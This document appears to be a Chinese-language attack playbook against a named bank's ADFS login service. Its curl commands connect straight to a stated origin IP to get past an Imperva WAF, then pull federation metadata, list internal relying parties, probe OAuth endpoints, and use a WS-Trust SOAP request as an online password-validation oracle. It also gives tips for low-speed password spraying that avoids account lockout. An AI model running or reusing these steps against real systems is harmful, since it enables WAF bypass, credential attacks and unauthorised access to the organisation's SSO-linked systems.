# ADFS 前置 Imperva：源站直连绕过 + WS-Trust 口令 oracle

## 1. 现象与结论

公网边缘（Imperva/Incapsula，本例 site 3016586）对目标域名**所有路径统一 403**，
响应是 759B 的 Incapsula incident 页（带 `X-Iinfo`、`incident ID`）。
这一步只能证明"边缘在拦"，**不能**证明端点不存在。

真实源站 `ORIGIN_IP:443` 上是 ADFS（前面还有 WAP）。源站只按 **SNI/Host** 做 vhost
路由，所以用 `curl --connect-to` 把 TCP 连到源站 IP、同时保持真实 SNI 与 Host，
即可完整绕过边缘。

## 2. 前置条件

1. 已知源站 IP（证书 CN 反查 / 历史 DNS / 被动测绘 / 同段扫描等）。
2. 本机若经 HTTP 代理：`--resolve` 无效（代理按 Host 分流，会拿到代理页或边缘页），
   **必须**用 `--connect-to`；必要时再加 `--noproxy '*'` 排除环境代理。
3. 源站只对 `SNI=Host=<目标域名>` 返回 ADFS；其它 SNI 不响应/握手失败，别误判成"源站不可达"。
4. 低速、正常浏览器 UA（单线程 ≥1s/req），否则 Imperva 可能改发 JS 挑战页 → 假阴性。

## 3. 复现步骤（每条都可直接跑）

```bash
T=fsi.ibercaja.es        # 换成目标域名
O=81.95.67.28            # 换成源站 IP

# 0) 基线：边缘 403（证明是 WAF 拦，不是 404）
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' \
  https://$T/federationmetadata/2007-06/federationmetadata.xml
# → 403 759

# 1) 联邦元数据（绕过后应为 200 + application/samlmetadata+xml）
curl -sk --connect-to $T:443:$O:443 \
  https://$T/federationmetadata/2007-06/federationmetadata.xml \
  -o fedmeta.xml -w '%{http_code} %{size_download} %{content_type}\n'
# → 200 71232 application/samlmetadata+xml
grep -o 'entityID="[^"]*"' fedmeta.xml | head
# → entityID="http://fsi.ibercaja.es/adfs/services/trust"
# 元数据内含 ADFS Signing / Encryption 证书（X509Certificate），可用于伪造/验证令牌、
# 判断是否轮换过密钥（结合历史元数据对比）。

# 2) IdP-initiated 登录页：匿名可读，泄漏 RP（依赖方）清单
curl -sk --connect-to $T:443:$O:443 \
  https://$T/adfs/ls/IdpInitiatedSignon.aspx -o idp.html -w '%{http_code} %{size_download}\n'
# → 200 14726
grep -oE 'value="[0-9a-f-]{36}"[^>]*>[^<]*' idp.html
# 本例匿名列出 5 个 RP：DES-/PRO-/PRU- 前缀的内部管理系统 SGVADMIN 与采购 SaaS JAGGAER（含 RP GUID）

# 3) MEX / WSDL（确认 trust 端点与绑定）
curl -sk --connect-to $T:443:$O:443 \
  "https://$T/adfs/services/trust/mex" -H 'Content-Type: application/soap+xml' \
  --data-binary @mex.xml -o mex.out -w '%{http_code}\n'

# 4) OIDC / OAuth 面
curl -sk --connect-to $T:443:$O:443 https://$T/adfs/.well-known/openid-configuration
# → 200 1906：issuer https://fsi.ibercaja.es/adfs
#   grant_types 含 password / device_code / client_credentials / jwt-bearer
#   scopes 含 logon_cert / vpn_cert / winhello_cert
curl -sk --connect-to $T:443:$O:443 -X POST https://$T/adfs/oauth2/token/ \
  -d 'grant_type=password&client_id=00000000-0000-0000-0000-000000000000&username=a&password=b&scope=openid'
# → 400 {"error":"invalid_client", ... MSIS9607 ...}  ← client_id 存在性 oracle（需合法 RP client_id 才能继续）

# 5) WS-Trust 2005/13 usernamemixed：在线口令校验 oracle
cat > rst13.xml <<'XML'
<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope"
            xmlns:a="http://www.w3.org/2005/08/addressing"
            xmlns:u="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd">
  <s:Header>
    <a:Action s:mustUnderstand="1">http://docs.oasis-open.org/ws-sx/ws-trust/200512/RST/Issue</a:Action>
    <a:To s:mustUnderstand="1">https://TARGET/adfs/services/trust/13/usernamemixed</a:To>
    <o:Security s:mustUnderstand="1" xmlns:o="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
      <u:Timestamp><u:Created>2026-01-01T00:00:00Z</u:Created><u:Expires>2026-01-01T00:10:00Z</u:Expires></u:Timestamp>
      <o:UsernameToken>
        <o:Username>probe@example.com</o:Username>
        <o:Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText">WrongPass!1</o:Password>
      </o:UsernameToken>
    </o:Security>
  </s:Header>
  <s:Body>
    <trust:RequestSecurityToken xmlns:trust="http://docs.oasis-open.org/ws-sx/ws-trust/200512">
      <trust:TokenType>urn:oasis:names:tc:SAML:2.0:assertion</trust:TokenType>
      <trust:RequestType>http://docs.oasis-open.org/ws-sx/ws-trust/200512/Issue</trust:RequestType>
      <trust:AppliesTo><a:EndpointReference><a:Address>urn:federation:MicrosoftOnline</a:Address></a:EndpointReference></trust:AppliesTo>
    </trust:RequestSecurityToken>
  </s:Body>
</s:Envelope>
XML

curl -sk --connect-to $T:443:$O:443 \
  -H 'Content-Type: application/soap+xml; charset=utf-8' \
  --data-binary @rst13.xml https://$T/adfs/services/trust/13/usernamemixed \
  -o rst13.out -w '%{http_code} %{size_download}\n'
# → 500 953
grep -o 'ID[0-9]\{4\}[^<]*' rst13.out
# → ID3242: The security token could not be authenticated or authorized.
# Subcode: a:FailedAuthentication  ⇒ 端点开启且确实校验了凭据
# 2005 版同样：https://$T/adfs/services/trust/2005/usernamemixed
```

## 4. 判据速查

| 响应 | 含义 |
|---|---|
| 403 + Incapsula incident 页（759B / `X-Iinfo`） | 还在打边缘，未绕过 |
| 200 + `application/samlmetadata+xml` + entityID | 绕成功，拿到联邦元数据 |
| 200 + `<select name="RelyingParty">` | IdP-initiated 匿名开放，泄漏 RP 清单 |
| SOAP Fault `ID3242` / `a:FailedAuthentication` | usernamemixed **开启**，凭据被真实校验 |
| SOAP Fault `ID3082` | 该 STS/端点未启用 → 放弃口令喷洒 |
| SOAP Fault `InvalidSecurity`（空用户名） | 请求格式问题，不是账号结论 |
| token 端点 `MSIS9607 invalid_client` | client_id 判定 oracle；需合法 RP client_id 才能走 password grant |

## 5. 影响与利用边界

- **不构成账号枚举**：不存在的账号 / 跨域用户名 / 格式错误返回没有任何可区分差异（都是 ID3242）。
- 真正的风险是：互联网侧开放了 **在线口令校验** 接口，可被低速凭据填充 / 口令喷洒利用；
  结合 IdP-initiated 页面泄漏的 RP（内部管理系统 + 采购 SaaS 的 SSO 信任），
  一旦某个低安全强度的 RP 账号被撞出，就能横向进入其信任链。
- 注意：ADFS 有智能锁定（默认 extranet 锁定阈值），喷洒必须极低速并先确认锁定策略，
  否则会把真实账号锁掉。
- OIDC 面 `logon_cert` / `vpn_cert` / `winhello_cert` scope 属于高价值（证书注册类），
  需要合法 client_id + 已认证用户才能继续，本轮未取得令牌。

## 6. 常见失败原因

1. 只请求 `https://域名/...`（走 DNS 到边缘）→ 永远 403，误判端点不存在。
2. 在 HTTP 代理环境用 `--resolve` → 代理按 Host 分流，结果不可信；用 `--connect-to` 或 `--noproxy '*'`。
3. 源站只认真实 SNI；换 IP 直连但 SNI 变成 IP 或空 → TLS 层就失败/无响应。
4. 请求过快或异常 UA → Imperva 返回 JS challenge 页（200 但内容是挑战脚本），当成"业务响应"会误判。
5. 看到 500 就认为失败 —— WS-Trust 的认证失败本来就是 HTTP 500 + SOAP Fault，必须读 Fault Subcode。